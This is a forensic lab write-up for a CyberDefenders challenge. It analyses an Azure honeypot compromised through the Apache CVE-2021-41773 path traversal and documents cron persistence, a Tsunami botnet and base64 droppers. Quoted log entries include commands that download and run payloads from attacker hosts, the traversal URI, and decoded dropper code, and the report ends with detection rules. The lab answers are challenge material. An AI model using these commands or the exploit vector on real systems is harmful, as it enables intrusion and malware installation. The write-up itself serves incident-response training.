# AzurePot Lab — Digital Forensics & Incident Response (DFIR) Report

| Field | Details |
| :--- | :--- |
| **Platform / Case** | CyberDefenders — AzurePot Lab |
| **Report Date** | November 30, 2026 |
| **Target System** | Ubuntu Linux VM in Microsoft Azure (`13.82.150.103` / `10.0.0.4`, kernel `5.4.0-1059-azure`) |
| **Vulnerable Service** | `Apache/2.4.49 (Unix)` — Path Traversal & RCE (`CVE-2021-41773`) |
| **Analyzed Artifacts** | `sdb.vhd` (disk image), `uac-ApacheWebServer-linux-20211208202503` (UAC live response), `ubuntu.20211208.mem` (RAM dump) |
| **Tools Used** | Autopsy, PowerShell (`Get-FileHash`), Sublime Text, VS Code, CyberChef, Volatility 3 (`2.28.2`) |

---

## 1. Executive Summary

This investigation covers the compromise of an internet-facing Ubuntu Linux honeypot deployed in Microsoft Azure running a vulnerable version of **Apache HTTP Server 2.4.49**. By exploiting **CVE-2021-41773** (Path Traversal leading to Remote Code Execution via `/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh`), multiple threat actors compromised the server between October and December 2021.

Key findings:
- **Persistence & Competitor Cleanup:** A root cron job running every minute (`/root/.remove.sh`) was installed to terminate competing cryptocurrency miners (`kinsing`, `kdevtmp`) running from `/tmp` and lock down `/tmp/k*` files with `444` permissions.
- **Tsunami Botnet Infection:** On November 11, 2021, an attacker from `141.135.85.36` downloaded an ELF botnet agent (`/var/tmp/dk86`, identified as **Tsunami**) from `138.197.206.223`.
- **Multi-Stage Dropper & Hidden Execution:** Via an HTTP `POST` request from `116.202.187.77:56590`, a Base64-encoded installer (`.install`) created hidden nested directories (`/var/tmp/.log/101068/.spoollog`), fetched `.src.sh` from C2 servers (`rr.blueheaven.live` / `116.203.212.184`), executed it in the background, and deleted itself. At the time of UAC live response collection, processes `6388` (`sleep`) and `20645` (`sh .src.sh` running as `daemon`) remained active from the deleted directory.
- **Additional Malicious Payloads:** Apache `mod_dumpio` error logs and in-memory Bash history revealed downloads of additional shell scripts (`0_linux.sh`, `0_cron.sh`, `ap.sh`, `unk.sh`) as well as Mozi botnet binaries (`Mozi.a`, `Mozi.m`).

---

## 2. Disk Image Analysis (`sdb.vhd`)

### Q1. Cleanup Script Scheduled Every Minute
**Question:** *There is a script that runs every minute to do cleanup. What is the name of the file?*  
**Answer:** `.remove.sh`

Inspecting `/var/spool/cron/crontabs/root` in **Autopsy** revealed a cron entry installed on `Mon Oct 11 20:05:59 2021` that executes `/root/.remove.sh` every minute (`* * * * *`):

```cron
* * * * * /root/.remove.sh
```

![Root crontab entry in Autopsy](screenshots/01_crontab_root.png)

---

### Q2–Q3. Terminated Crypto Miner & Modified File Permissions
**Question Q2:** *The script in Q1 terminates processes associated with two Bitcoin miner malware files. What is the name of 1st malware file?*  
**Answer Q2:** `kinsing`

**Question Q3:** *The script changes the permissions for some files. What is their new permission?*  
**Answer Q3:** `444`

Examining `/root/.remove.sh` (size `160` bytes, created `2021-10-11 23:05:28 MSK`) revealed the following script:

```bash
#!/bin/bash
for PID in `ps -ef | egrep "kinsing|kdevtmp" | grep "/tmp" | awk '{ print $2 }'`
    kill -9 $PID
done
chown root.root /tmp/k*
chmod 444 /tmp/k*
```

The script forcefully kills processes matching **`kinsing`** or **`kdevtmp`** running out of `/tmp`, reassigns ownership of `/tmp/k*` to `root:root`, and sets permissions to **`444`** (read-only) to prevent re-execution or modification by competing miners.

![Contents of /root/.remove.sh in Autopsy](screenshots/02_remove_sh.png)

---

### Q4–Q5. Botnet Agent Identification, SHA-256 Hash & Malware Family
**Question Q4:** *What is the SHA256 of the botnet agent file?*  
**Answer Q4:** `0E574FD30E806FE4298B3CBCCB8D1089454F42F52892F87554325CB352646049`

**Question Q5:** *What is the name of the botnet in Q4?*  
**Answer Q5:** `Tsunami`

Inside `/var/tmp`, a suspicious ELF executable named **`dk86`** was identified (`MIME Type: application/x-executable`, size `48,748` bytes, created/modified `2021-11-11 22:09:51 MSK` / `19:09:51 UTC`).

![Metadata of /var/tmp/dk86 in Autopsy](screenshots/03_dk86_metadata.png)

After exporting `dk86`, its SHA-256 hash was calculated using PowerShell:

```powershell
Get-FileHash .\dk86 -Algorithm SHA256
# 0E574FD30E806FE4298B3CBCCB8D1089454F42F52892F87554325CB352646049
```

![SHA-256 hash calculation for dk86](screenshots/04_dk86_sha256.png)

Threat intelligence lookup (VirusTotal) of this hash confirmed the binary belongs to the **Tsunami** (also known as *Kaiten*) Linux botnet family.

---

### Q6–Q7. Attacker IP Address & Botnet Download URL
**Question Q6:** *What IP address matches the creation timestamp of the botnet agent file in Q4?*  
**Answer Q6:** `141.135.85.36`

**Question Q7:** *What URL did the attacker use to download the botnet agent?*  
**Answer Q7:** `http://138.197.206.223:80/wp-content/themes/twentysixteen/dk86`

Correlating the creation timestamp of `/var/tmp/dk86` (`Nov 11, 2021 ~19:07–19:09 UTC`) with Apache's `error_log` (with `mod_dumpio` enabled) uncovered the exact command injection payload sent by **`141.135.85.36:51774`**:

```text
[Thu Nov 11 19:07:41.956674 2021] [dumpio:trace7] [pid 804:tid 139978797401856] mod_dumpio.c(103):
[client 141.135.85.36:51774] mod_dumpio: dumpio_in (data-HEAP):
echo; wget -O dk86 http://138.197.206.223:80/wp-content/themes/twentysixteen/dk86; chmod +x dk86; ./dk86 &;
```

![Apache error_log entry showing dk86 download](screenshots/05_apache_error_log_dk86.png)

---

### Q8. Base64 Dropper Analysis & Self-Deleting Installer File
**Question:** *What is the name of the file that the attacker downloaded to execute the malicious script and subsequently remove itself?*  
**Answer:** `.install`

Base64-encoded payloads recovered from the Apache logs were decoded using **CyberChef**:

1. The first snippet checks whether `.src.sh` is already running on the host:

```bash
if [ ! "$(ps aux | grep -v grep | grep '.src.sh')" ]; then
    printf %b "no process\n"
else
    printf %b "running\n"
fi
```

![CyberChef decoding of the .src.sh process check](screenshots/06_cyberchef_src_check.png)

2. The main dropper searches for a writable directory (`/var/log`, home directory, `/var/tmp`, or `/tmp`), creates hidden directories `.log/101001` through `.log/101100/.spoollog`, writes `apache` to `.pinfo`, and beacons to `http://rr.blueheaven.live/1010/online.php` using HTTP basic authentication (`client:%@123-456@%`).

![CyberChef decoding of dropper stage 1](screenshots/07_cyberchef_dropper_part1.png)

![CyberChef decoding of dropper stage 2 checking .src.sh and .cron.sh](screenshots/08_cyberchef_dropper_part2.png)

3. In the final stage, the script contacts `116.203.212.184` (`src.php` and `b64.php`), saves and launches `.src.sh` in the background, and removes the installer itself with **`rm -rf .install`**:

```bash
if [ "$enable" -eq "1" ]; then
    rm -rf .miniconda.sh .api .ipid .spid .cron.sh .src.sh; $CURL -s http://$DOM/1010/b64.php -u client:%@123-456@% --data-urlencode "s=$base" -o .src.sh 2> /dev/null && chmod +x .src.sh > /dev/null 2>&1
    sh .src.sh > /dev/null 2>&1 &
fi
rm -rf .install
```

![Final section of decoded script showing .src.sh execution and rm -rf .install](screenshots/09_cyberchef_install_cleanup.png)

---

### Q9. Downloaded Malicious Shell Scripts (`.sh`)
**Question:** *The attacker downloaded SH scripts. What are the names of these files?*  
**Answer:** `0_linux.sh,0_cron.sh,ap.sh`

Searching Apache's `error_log` (`mod_dumpio`) for `curl` and `wget` activity in November 2021 revealed multiple shell script downloads:

- **November 14, 2021 (`08:11:57 UTC`), client `40.117.148.240:36496`:** download and execution of `0_linux.sh` (alongside `0_cron.sh`) inside `/dev/shm` from `103.55.36.245`:
  ```bash
  cd /dev/shm ; curl -s http://103.55.36.245/0_linux.sh -o 0_linux.sh || wget -q -O 0_linux.sh http://103.55.36.245/0_linux.sh; chmod 777 0_linux.sh; sh 0_linux.sh
  ```

![Apache error_log showing 0_linux.sh download](screenshots/10_apache_error_log_0_linux_sh.png)

- **November 18, 2021 (`06:17:29 UTC`), client `45.8.127.3:33024`:** direct pipe-to-bash execution of `ap.sh` from `45.137.155.55`:
  ```bash
  (curl -s 45.137.155.55/ap.sh||wget -q -O- 45.137.155.55/ap.sh)|bash
  ```

![Apache error_log showing ap.sh download and execution](screenshots/11_apache_error_log_ap_sh.png)

---

## 3. Live Response Artifact Analysis (`UAC`)

### Q10. Suspicious Processes Running from a Deleted Directory
**Question:** *Two suspicious processes were running from a deleted directory. What are their PIDs?*  
**Answer:** `6388, 20645`

Searching `live_response/process/lsof_-nPl.txt` for `(deleted)` identified two active processes whose current working directory (`cwd`) pointed to the deleted hidden folder `/var/tmp/.log/101068/.spoollog (deleted)`:

- **PID `6388`** — `sleep` (`/bin/sleep`), `cwd`: `/var/tmp/.log/101068/.spoollog (deleted)`.

![Process sleep (PID 6388) running from deleted directory in lsof_-nPl.txt](screenshots/12_uac_lsof_pid_6388.png)

- **PID `20645`** — `sh` (`/bin/dash`), `cwd`: `/var/tmp/.log/101068/.spoollog (deleted)` with file descriptor `10r` holding open `/var/tmp/.log/101068/.spoollog/.src.sh (deleted)`.

![Process sh (PID 20645) and deleted .src.sh script in lsof_-nPl.txt](screenshots/13_uac_lsof_pid_20645.png)

---

### Q11. Command Line of Process `20645`
**Question:** *What is the suspicious command line associated with the PID that ends with `45` in Q10?*  
**Answer:** `sh .src.sh`

Inspecting `live_response/process/proc/20645/` confirmed the executable and argument:
- `comm.txt` → `sh`
- `cmdline.txt` → `.src.sh`

![Process name in proc/20645/comm.txt](screenshots/14_uac_proc_20645_comm.png)

![Command-line argument in proc/20645/cmdline.txt](screenshots/15_uac_proc_20645_cmdline.png)

---

### Q12. Remote IP Address and Port Used in the Attack (`environ.txt`)
**Question:** *UAC gathered some data from the second process in Q10. What is the remote IP address and remote port that was used in the attack?*  
**Answer:** `116.202.187.77:56590`

Because PID `20645` was spawned via Apache CGI exploitation, `live_response/process/proc/20645/environ.txt` preserved the full HTTP CGI environment of the attack:

- `REMOTE_ADDR=116.202.187.77`
- `REMOTE_PORT=56590`
- `REQUEST_URI=/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh` *(CVE-2021-41773 exploit vector)*
- `SERVER_SOFTWARE=Apache/2.4.49 (Unix)`
- `HTTP_USER_AGENT=curl/7.79.1`
- `HTTP_HOST=13.82.150.103` / `SERVER_ADDR=10.0.0.4`
- `HOME=/var/tmp/.log/101068/.spoollog/.api`

![Environment variables of PID 20645 in environ.txt](screenshots/16_uac_proc_20645_environ.png)

---

### Q13. User Account Executing `sh .src.sh`
**Question:** *Which user was responsible for executing the command in Q11?*  
**Answer:** `daemon`

The process listing (`ps`) confirmed that PID `20645` (`sh .src.sh`, started on November 14) executed under the Apache service account **`daemon`**:

```text
daemon   20645  0.5  0.0   4632   756 ?        S    Nov14 181:59 sh .src.sh
```

![Process listing entry for PID 20645 running as daemon](screenshots/17_uac_ps_pid_20645_daemon.png)

---

### Q14. Two Suspicious Shell Processes Running from `/tmp`
**Question:** *Two suspicious shell processes were running from the `tmp` folder. What are their PIDs?*  
**Answer:** `15853, 21785`

Filtering `lsof_-nPl.txt` for shell processes (`sh` / `/bin/dash`) with their working directory (`cwd`) specifically set to **`/tmp`** (excluding PID `20645`, which ran from `/var/tmp`) identified two suspicious processes with `stdin` attached to a FIFO pipe and `stdout`/`stderr` redirected to `/dev/null`:

- **PID `15853`** (`sh` → `/bin/dash`, `cwd: /tmp`)

![Shell process PID 15853 running with cwd /tmp](screenshots/18_uac_lsof_tmp_pid_15853.png)

- **PID `21785`** (`sh` → `/bin/dash`, `cwd: /tmp`)

![Shell process PID 21785 running with cwd /tmp](screenshots/19_uac_lsof_tmp_pid_21785.png)

---

## 4. Memory Dump Analysis (`ubuntu.20211208.mem`)

### Q15. MAC Address Extraction via Volatility 3
**Question:** *What is the MAC address of the captured memory?*  
**Answer:** `00:22:48:26:3b:16`

With the appropriate Linux ISF symbol table loaded for kernel `5.4.0-1059-azure`, running the `linux.ip.Link` plugin in **Volatility 3** (`2.28.2`) enumerated the host's network interfaces:

```bash
vol -f ubuntu.20211208.mem linux.ip.Link
```

The primary network interface `eth0` has the MAC address **`00:22:48:26:3b:16`** (OUI `00:22:48` belongs to Microsoft / Azure).

![Volatility 3 linux.ip.Link output showing eth0 MAC address](screenshots/20_vol3_linux_ip_link_mac.png)

---

### Q16. Downloaded Shell Script from In-Memory Bash History
**Question:** *Based on Bash history. The attacker downloaded the SH script. What is the name of the file?*  
**Answer:** `unk.sh`

Running `linux.bash.Bash` in Volatility 3 and filtering for `wget` recovered the bash command history directly from memory:

```bash
vol -f ubuntu.20211208.mem linux.bash.Bash | grep wget
```

Within `bash` (`PID 4205`), the command history recorded the download of **`unk.sh`** (`wget http://185.191.32.198/unk.sh`), along with additional suspicious downloads (`http://88.218.227.141/wget.sh`, `http://45.95.169.50/bins/`, `http://27.45.14.231:58061/Mozi.a`, and `http://61.54.199.59:59245/Mozi.m`).

![Volatility 3 linux.bash.Bash output filtered by wget](screenshots/21_vol3_linux_bash_history.png)

---

## 5. Incident Timeline

| Timestamp (UTC) | Artifact Source | Event |
| :--- | :--- | :--- |
| `2021-10-11 20:05` | `sdb.vhd` (`crontab`, `/root/.remove.sh`) | Root cron job `* * * * * /root/.remove.sh` installed to kill `kinsing`/`kdevtmp` miners and set `/tmp/k*` permissions to `444`. |
| `2021-11-11 19:07` | `sdb.vhd` (`error_log`, `/var/tmp/dk86`) | Attacker `141.135.85.36:51774` exploited Apache to download and execute the **Tsunami** botnet agent (`dk86`) from `138.197.206.223`. |
| `2021-11-14 08:11` | `sdb.vhd` (`error_log`) | Client `40.117.148.240:36496` triggered download and execution of `0_linux.sh` (and `0_cron.sh`) in `/dev/shm` from `103.55.36.245`. |
| `2021-11-14` | `UAC` (`ps`, `proc/20645/environ.txt`) | Client `116.202.187.77:56590` (`curl/7.79.1`) exploited CVE-2021-41773, deploying `.install` → `/var/tmp/.log/101068/.spoollog/.src.sh` as `daemon` (PID `20645`), then deleted the files and directory. |
| `2021-11-18 06:17` | `sdb.vhd` (`error_log`) | Client `45.8.127.3:33024` executed `ap.sh` directly via `curl/wget \| bash` from `45.137.155.55`. |
| `2021-12-08 16:12` | `ubuntu.20211208.mem` (`linux.bash.Bash`) | In-memory history of `bash` (PID `4205`) recorded `wget` downloads of `unk.sh`, `wget.sh`, `Mozi.a`, and `Mozi.m`. |
| `2021-12-08 20:25` | `UAC` + `ubuntu.20211208.mem` | UAC live response and RAM acquisition performed; suspicious processes `6388`, `20645`, `15853`, and `21785` remained active. |

---

## 6. Indicators of Compromise (IOCs)

### Network Indicators
| Type | Value | Context |
| :--- | :--- | :--- |
| IPv4 | `141.135.85.36` | Attacker IP (exploitation & `dk86` deployment) |
| IPv4 | `138.197.206.223` | Payload host serving Tsunami botnet agent (`dk86`) |
| IPv4 | `116.202.187.77:56590` | Attacker IP/port (CVE-2021-41773 → `sh .src.sh`, PID `20645`) |
| Domain / IPv4 | `rr.blueheaven.live`, `116.203.212.184` | C2 infrastructure used by `.install` / `.src.sh` dropper |
| IPv4 | `40.117.148.240`, `103.55.36.245` | Attacker IP and payload host for `0_linux.sh` / `0_cron.sh` |
| IPv4 | `45.8.127.3`, `45.137.155.55` | Attacker IP and payload host for `ap.sh` |
| IPv4 | `185.191.32.198` | Payload host for `unk.sh` |
| IPv4 | `88.218.227.141`, `45.95.169.50`, `27.45.14.231`, `61.54.199.59` | Payload hosts for `wget.sh`, `bins/`, `Mozi.a`, `Mozi.m` |
| URL | `http://138.197.206.223:80/wp-content/themes/twentysixteen/dk86` | Tsunami botnet download URL |

### Host Indicators
| Type | Value | Description |
| :--- | :--- | :--- |
| SHA-256 | `0E574FD30E806FE4298B3CBCCB8D1089454F42F52892F87554325CB352646049` | `/var/tmp/dk86` (Tsunami ELF botnet agent) |
| File Path | `/root/.remove.sh`, `/var/spool/cron/crontabs/root` | Cron persistence and competing miner killer |
| File Path | `/var/tmp/.log/101068/.spoollog/.src.sh` | Deleted on-disk script kept running in memory |
| File Name | `.install`, `0_linux.sh`, `0_cron.sh`, `ap.sh`, `unk.sh` | Malicious dropper and shell scripts |
| MAC Address | `00:22:48:26:3b:16` | `eth0` MAC address of the compromised Azure VM |

---

## 7. MITRE ATT&CK Mapping

| Tactic | Technique | ID | Evidence in Case |
| :--- | :--- | :--- | :--- |
| **Initial Access** | Exploit Public-Facing Application | `T1190` | Exploitation of `CVE-2021-41773` on `Apache/2.4.49` via `/cgi-bin/.%2e/.../bin/sh` |
| **Execution** | Command and Scripting Interpreter: Unix Shell | `T1059.004` | Execution of `sh .src.sh`, `0_linux.sh`, `ap.sh`, and `unk.sh` via `/bin/dash` and `bash` |
| **Persistence** | Scheduled Task/Job: Cron | `T1053.003` | Every-minute execution of `/root/.remove.sh` via root's `crontab` |
| **Defense Evasion** | Indicator Removal: File Deletion | `T1070.004` | Self-deletion (`rm -rf .install`) and active processes (`6388`, `20645`) running from deleted directories |
| **Defense Evasion** | Obfuscated Files or Information | `T1027` | Base64-encoded shell droppers delivered via HTTP requests |
| **Defense Evasion** | Hide Artifacts: Hidden Files and Directories | `T1564.001` | Dot-prefixed hidden artifacts (`.remove.sh`, `.install`, `.log`, `.spoollog`, `.src.sh`) |
| **Command and Control** | Ingress Tool Transfer | `T1105` | Downloading `dk86`, `0_linux.sh`, `ap.sh`, and `unk.sh` via `wget` and `curl` |

---

## 8. Remediation & Detection Recommendations

1. **Patch the Root Cause:** Upgrade Apache HTTP Server to a patched release (above `2.4.51`), disable `mod_cgi` if not strictly required, and restrict access to `/cgi-bin/`.
2. **Containment & Eradication:** Isolate the VM, terminate active malicious processes (`6388`, `20645`, `15853`, `21785`), remove unauthorized cron jobs from `/var/spool/cron/crontabs/root`, purge `/tmp`, `/var/tmp`, and `/dev/shm`, and rebuild the host from a trusted gold image.
3. **Detection Engineering (SOC / SIEM):**
   - Alert on encoded path traversal strings (`/.%2e/`, `%2e%2e`, `/cgi-bin/`) in web server logs.
   - Monitor for shell interpreters (`sh`, `dash`, `bash`) spawned by web server accounts (`daemon`, `www-data`) or running with `cwd` inside `/tmp`, `/var/tmp`, `/dev/shm`, or `(deleted)` paths.
   - Enable `auditd` rules monitoring writes to `/var/spool/cron/crontabs/` and `/etc/cron*`.
